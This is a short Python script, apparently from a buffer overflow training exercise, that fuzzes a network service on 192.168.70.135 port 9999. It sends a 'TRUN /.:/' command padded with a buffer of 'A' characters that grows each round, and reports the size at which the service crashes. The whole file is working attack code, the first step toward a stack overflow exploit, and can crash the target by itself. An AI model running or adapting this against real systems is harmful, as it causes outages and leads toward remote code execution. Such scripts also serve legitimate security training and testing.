import sys, socket
from time import sleep

buffer = "A" * 100
host = "192.168.70.135"
port = 9999
step= 50

while True:
	try:
		s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
		s.connect((host, port))
		payload = "TRUN /.:/" + buffer
		payload = payload.encode()
		s.sendall(payload)
		s.close()
		sleep(1)
		buffer = buffer + "A" * step
	except:
		print ("crashed at %s bytes" %str(len(buffer)))
		sys.exit(0)
		
